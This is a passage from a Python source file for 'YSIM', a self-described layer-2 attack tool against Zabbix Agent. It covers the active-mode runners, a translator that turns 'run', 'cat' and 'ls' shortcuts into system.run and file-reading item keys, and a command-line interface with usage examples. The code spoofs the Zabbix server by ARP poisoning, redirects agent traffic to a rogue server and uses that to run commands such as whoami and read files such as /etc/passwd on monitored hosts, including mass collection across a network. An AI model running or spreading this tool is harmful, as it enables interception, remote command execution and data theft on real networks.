        args.spoofed_ip,
        raw_output=args.no_table,
        output_file=args.output,
    )
    server: Optional[ActiveServer] = None

    try:
        server = ActiveServer(("0.0.0.0", args.port), ActiveHandler)
        server.state = state

        if redirect_all:
            redirect_all.install()

        send_arp_broadcast(args.interface, args.spoofed_ip)
        print(f"[*] Server on port {args.port}. Waiting for connections...")
        start_timer(shutdown_trigger, args.scan_duration, state)
        serve_until_stopped(server, shutdown_trigger)
        print_discovered_hosts(state)
        
        if args.output and state.results:
            save_results_to_file(args.output, state.results)
            
    except KeyboardInterrupt:
        print("\n[*] Exiting...")
    finally:
        shutdown_trigger.set()
        if redirect_all:
            redirect_all.remove()
        if server is not None:
            server.server_close()

    return 0


def run_active_mode(args: argparse.Namespace) -> int:
    shutdown_trigger = threading.Event()
    state = ActiveAgentState(
        shutdown_trigger,
        args.interface,
        args.spoofed_ip,
        target_host=args.host,
        item=args.command,
        raw_output=args.no_table,
        output_file=args.output,
    )
    is_mass = state.is_mass_action

    print(
        "[*] Mass processing mode for active agents started."
        if is_mass
        else f"[*] Waiting for active agent '{args.host}'."
    )

    redirect_single = (
        RedirectRule(
            args.interface,
            args.agent_ip,
            args.spoofed_ip,
            DEFAULT_SERVER_PORT,
            args.port,
        )
        if args.agent_ip
        else None
    )
    redirect_all = AutoMassRedirect(args.interface, args.spoofed_ip) if args.redirect_all else None
    server: Optional[ActiveServer] = None

    try:
        server = ActiveServer(("0.0.0.0", args.port), ActiveHandler)
        server.state = state

        if redirect_single:
            redirect_single.install()
        if redirect_all:
            redirect_all.install()

        if args.agent_ip:
            send_unicast_arp_reply(args.interface, args.agent_ip, args.spoofed_ip)
        else:
            send_arp_broadcast(args.interface, args.spoofed_ip)

        print(f"[*] Server on port {args.port}...")
        start_timer(shutdown_trigger, args.scan_duration, state)

        if is_mass:
            threading.Thread(
                target=run_arp_keep_alive_loop,
                args=(shutdown_trigger, args.interface, args.spoofed_ip),
                daemon=True,
            ).start()

        serve_until_stopped(server, shutdown_trigger)
        
        if args.output and state.results:
            save_results_to_file(args.output, state.results)
            
    except KeyboardInterrupt:
        print("\n[*] Interrupted.")
    finally:
        shutdown_trigger.set()
        if redirect_single:
            redirect_single.remove()
        if redirect_all:
            redirect_all.remove()
        if server is not None:
            server.server_close()
        if is_mass:
            send_mass_restore_arp_broadcast(args.interface, args.spoofed_ip)
        print("[*] Network settings cleaned up.")

    return 0


# ============================================================
# Short commands (zpt style)
# ============================================================


def _strip_quotes(token: str) -> str:
    if len(token) >= 2 and token[0] == token[-1] and token[0] in "\"'":
        return token[1:-1]
    return token


def _zbx_quote_param(text: str) -> str:
    """
    Quote text as one double-quoted Zabbix item key parameter: backslash -> \\,
    double quote -> \" (https://www.zabbix.com/documentation/current/en/manual/appendix/escaping).
    A quoted parameter keeps spaces intact and may contain , ] and cmd metacharacters.
    """
    return '"' + text.replace("\\", "\\\\").replace('"', '\\"') + '"'


def _requote_arg(token: str) -> str:
    """
    Restore quotes lost on the shell/REPL boundary: a token that contains
    whitespace and is not already part of a quoted group ("echo ... fragments)
    is wrapped in double quotes so cmd still sees it as a single argument.
    """
    if token and any(ch.isspace() for ch in token) and not (token[0] == '"' or token[-1] == '"'):
        return f'"{token}"'
    return token


def translate_item_key(command: str) -> str:
    """
    Translate a short command (ls/cat/run/...) into a full item key.

    Full keys (containing '[') and unknown words are returned unchanged
    (backward compatibility). The ls/cat path may contain spaces (Windows
    paths), quotes are optional. Raises ValueError if a short command is
    incomplete.
    """
    text = command.strip()
    if not text:
        return text

    try:
        tokens = shlex.split(text, posix=False)
    except ValueError:
        tokens = text.split()

    if not tokens:
        return text

    first, rest = tokens[0], tokens[1:]

    # Already a full item key — pass as is
    if "[" in first:
        return text

    cmd = first.lower()

    if cmd in ("run", "systemrun"):
        if not rest:
            raise ValueError(f"{cmd}: provide a command (e.g.: -c 'run whoami')")
        # -e/--enc must be the FIRST argument (so a literal -e inside the command,
        # e.g. findstr -e, is left untouched). Unlike cat, no encoding parameter is
        # appended to the key: the command is wrapped so the console codepage is
        # switched to UTF-8 (chcp 65001) before it runs — Windows targets only.
        tail = list(rest)
        encoding = None
        if tail and tail[0].lower() in ("-e", "--enc"):
            if len(tail) < 2:
                raise ValueError(f"{cmd}: provide an encoding after the -e/--enc flag (e.g.: -c '{cmd} -e cp1251 tasklist /v')")
            encoding = _strip_quotes(tail[1])
            tail = tail[2:]
        if not tail:
            raise ValueError(f"{cmd}: provide a command after the -e/--enc flag (e.g.: -c '{cmd} -e cp1251 whoami')")
        command = " ".join(_requote_arg(t) for t in tail)
        if encoding:
            command = f"cmd /c chcp 65001 > nul & {command}"
        return f"system.run[{_zbx_quote_param(command)}]"

    if cmd == "ls":
        if not rest:
            raise ValueError('ls: provide a path (e.g.: -c "ls C:\\\\Users" or -c "ls /var/log 1")')
        # The path may contain spaces (Windows): depth is an integer as the
        # last argument, otherwise the whole tail is treated as one path
        depth_text = None
        path_tokens = rest
        if len(rest) >= 2:
            try:
                depth_text = str(int(_strip_quotes(rest[-1])))
            except ValueError:
                depth_text = None
            if depth_text is not None:
                path_tokens = rest[:-1]
        path = " ".join(_strip_quotes(token) for token in path_tokens)
        depth = depth_text or "0"
        return f"vfs.dir.get[{path},,,,,{depth},,,,,]"

    if cmd == "cat":
        if not rest:
            raise ValueError('cat: provide a file (e.g.: -c "cat /etc/passwd" or -c "cat C:\\\\file.txt")')
        # Spaces in the path (Windows) are fine without quotes; encoding: -e/--enc (e.g.: cp1251)
        encoding = None
        tail = list(rest)
        lowered = [token.lower() for token in tail]
        for flag in ("-e", "--enc"):
            if flag in lowered:
                idx = lowered.index(flag)
                if idx + 1 >= len(tail):
                    raise ValueError("cat: provide an encoding after the -e/--enc flag (e.g.: cp1251)")
                encoding = _strip_quotes(tail[idx + 1])
                del tail[idx:idx + 2]
                break
        if not tail:
            raise ValueError('cat: provide a file after the -e/--enc flag (e.g.: -c "cat C:\\\\log.txt -e cp1251")')
        path = " ".join(_strip_quotes(token) for token in tail)
        if encoding:
            return f"vfs.file.contents[{path},{encoding}]"
        return f"vfs.file.contents[{path}]"

    if cmd == "raw":
        if not rest:
            raise ValueError("raw: provide a full item key (e.g.: -c 'raw vfs.file.size[/etc/passwd]')")
        return _strip_quotes(rest[0])

    # Unknown word — treat as a full/bare item key (backward compatibility)
    return text


# ============================================================
# CLI
# ============================================================


def build_parser() -> argparse.ArgumentParser:
    examples_help = """
Usage examples:

1. PASSIVE AGENTS (port 10050)
   # Discover passive agents
   sudo python3 %(prog)s -i <interface> -s <zabbix_server_ip> \\
       --discover-passive CIDR

   # Mass item execution
   sudo python3 %(prog)s -i <interface> -s <zabbix_server_ip> \\
       --discover-passive CIDR -c "system.uname"
 
   # Single item execution
   sudo python3 %(prog)s -i <interface> -s <zabbix_server_ip> \\
       -t <agent_ip> -c "system.uname"

2. ACTIVE AGENTS (port 10051)
   # Discover active agents
   sudo python3 %(prog)s -i <interface> -s <zabbix_server_ip> \\
       --discover-active --redirect-all --scan-duration 30

   # Mass data collection
   sudo python3 %(prog)s -i <interface> -s <zabbix_server_ip> \\
       --active-mode --redirect-all \\
       -c "vfs.dir.get[C:\\\\Users,,,,,0,,,,,]" \\
       --scan-duration 30 -o results.json

   # Single active agent check
   sudo python3 %(prog)s -i <interfaces> -s <zabbix_server_ip> \\
       --active-mode --agent-ip <agent_ip> --host <agent_hostname> \\
       -c "system.run[whoami]"

3. SHORT COMMANDS (e.g -c 'run whoami'):
   ls C:\\Users                    - list a directory (vfs.dir.get, top level)
   ls /var/log 1                   - recursive listing (depth=1)
   cat /etc/passwd                 - file contents (vfs.file.contents)
   cat C:\\Users\\log.txt          - the same on Windows; spaces in the path are fine without quotes
   cat C:\\log.txt -e cp1251       - read with an encoding (-e/--enc flag)
   run whoami                      - run a command (system.run, wait for output)
   run -e cp1251 tasklist /v       - Windows: chcp 65001 (console -> UTF-8) before the command
   raw vfs.file.size[/etc/passwd]  - send a full item key as is

"""

    parser = argparse.ArgumentParser(
        prog="ysim.py",
        description="YSIM - L2 attack tool against Zabbix Agent",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=examples_help,
    )

    parser.add_argument("-i", "--interface", required=True, help="Network interface (e.g.: eth0, wlan0)")
    parser.add_argument("-s", "--spoofed-ip", required=True, help="IP address of the Zabbix Server to spoof")
    parser.add_argument(
        "-c", "--command", default="system.uname",
        help="Zabbix item key OR short command: ls <path> [depth] | cat <file> [-e enc] | run [-e enc] <command> | "
             "raw <key> (full keys containing '[' are passed as is)",
    )
    parser.add_argument("-o", "--output", help="Save results to a file (JSON, CSV or TXT)")

    mode = parser.add_mutually_exclusive_group(required=True)
    mode.add_argument("--discover-passive", metavar="CIDR", help="Discover passive agents in a subnet (e.g.: 192.168.1.0/24)")
    mode.add_argument("--discover-active", action="store_true", help="Discover active agents on the network")
    mode.add_argument("--active-mode", action="store_true", help="Work with an active agent (send commands)")
    mode.add_argument("-t", "--target-ip", help="IP address of a passive Zabbix Agent to test")

    parser.add_argument("--target-port", type=int, default=DEFAULT_AGENT_PORT, 
                       help=f"Passive agent port (default: {DEFAULT_AGENT_PORT})")
    parser.add_argument("--source-port", type=int, 
                       help="Source TCP port (random if not set)")
    parser.add_argument("--timeout", type=float, default=DEFAULT_TIMEOUT, 
                       help=f"TCP connection timeout in seconds (default: {DEFAULT_TIMEOUT})")
    parser.add_argument("--arp-delay", type=float, default=DEFAULT_ARP_DELAY, 
                       help=f"Delay after sending ARP. Increase for slow networks (default: {DEFAULT_ARP_DELAY})")
    parser.add_argument("--arp-scan-timeout", type=float, default=DEFAULT_ARP_SCAN_TIMEOUT, 
                       help=f"Timeout waiting for ARP replies. Increase for large subnets (default: {DEFAULT_ARP_SCAN_TIMEOUT})")
    parser.add_argument("--no-table", action="store_true", 
                       help="Print JSON without table formatting")
    parser.add_argument("-d", "--debug", action="store_true", 
                       help="Verbose debug output")

    parser.add_argument("--redirect-all", action="store_true", 
                       help="Add the server IP address to the interface for mass interception")
    parser.add_argument("--agent-ip", 
                       help="IP address of the active agent (for a single check)")
    parser.add_argument("--host", 
                       help="Hostname of the active agent in Zabbix (for a single check)")
    parser.add_argument("-p", "--port", type=int, default=DEFAULT_SERVER_PORT, 
                       help=f"Local server port (default: {DEFAULT_SERVER_PORT})")
    parser.add_argument("--scan-duration", type=int, default=DEFAULT_SCAN_DURATION, 
                       help=f"Scan duration in seconds; 0 = until Ctrl+C (default: {DEFAULT_SCAN_DURATION})")

    return parser


def validate_args(parser: argparse.ArgumentParser, args: argparse.Namespace) -> None:
    try:
        ipaddress.ip_address(args.spoofed_ip)
    except ValueError:
        parser.error(f"Invalid IP: {args.spoofed_ip}")

    if args.target_ip:
        try:
            ipaddress.ip_address(args.target_ip)
        except ValueError:
            parser.error(f"Invalid target IP: {args.target_ip}")

    if args.agent_ip:
        try:
            ipaddress.ip_address(args.agent_ip)
        except ValueError:
            parser.error(f"Invalid agent IP: {args.agent_ip}")

    if args.active_mode and not args.host and not args.redirect_all:
        parser.error("For --active-mode specify --host or --redirect-all")

    if args.active_mode and args.agent_ip and not args.host:
        parser.error("With --agent-ip in --active-mode also specify --host")

    if args.discover_active and args.host:
        parser.error("--host is only used together with --active-mode")

    if not 1 <= args.port <= 65535:
        parser.error(f"--port must be in range 1..65535 (got {args.port})")

    if not 1 <= args.target_port <= 65535:
        parser.error(f"--target-port must be in range 1..65535 (got {args.target_port})")

    if args.source_port is not None and not 1 <= args.source_port <= 65535:
        parser.error(f"--source-port must be in range 1..65535 (got {args.source_port})")

    if args.timeout <= 0:
        parser.error(f"--timeout must be > 0 (got {args.timeout})")

    if args.arp_delay < 0:
        parser.error(f"--arp-delay cannot be negative (got {args.arp_delay})")
    
    if args.arp_scan_timeout <= 0:
        parser.error(f"--arp-scan-timeout must be > 0 (got {args.arp_scan_timeout})")
    
    if args.scan_duration < 0:
        parser.error(f"--scan-duration cannot be negative (got {args.scan_duration})")

    if args.discover_passive:
        try:
            ipaddress.ip_network(args.discover_passive, strict=False)
        except ValueError:
            parser.error(f"Invalid CIDR: {args.discover_passive}")


def main() -> int:
    parser = build_parser()
    args = parser.parse_args()
    validate_args(parser, args)

    try:
        translated = translate_item_key(args.command)
    except ValueError as exc:
        parser.error(str(exc))

    if translated != args.command:
        print(f"[*] Short command '{args.command}' -> item key: {translated}")
    args.command = translated

    if os.geteuid() != 0:
        parser.error("This script must be run as root (sudo)")

    conf.iface = args.interface

    if args.discover_passive:
        return run_discovery_passive(args)
    if args.target_ip:
        return run_single_target(args)
    if args.discover_active:
        return run_discovery_active(args)
    if args.active_mode:
        return run_active_mode(args)

    parser.error("No operation mode selected")
    return 2


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print("\n[*] Interrupted by user.")
        sys.exit(130)
    except Exception as exc:
        print(f"[!] Error: {exc}", file=sys.stderr)
        sys.exit(1)
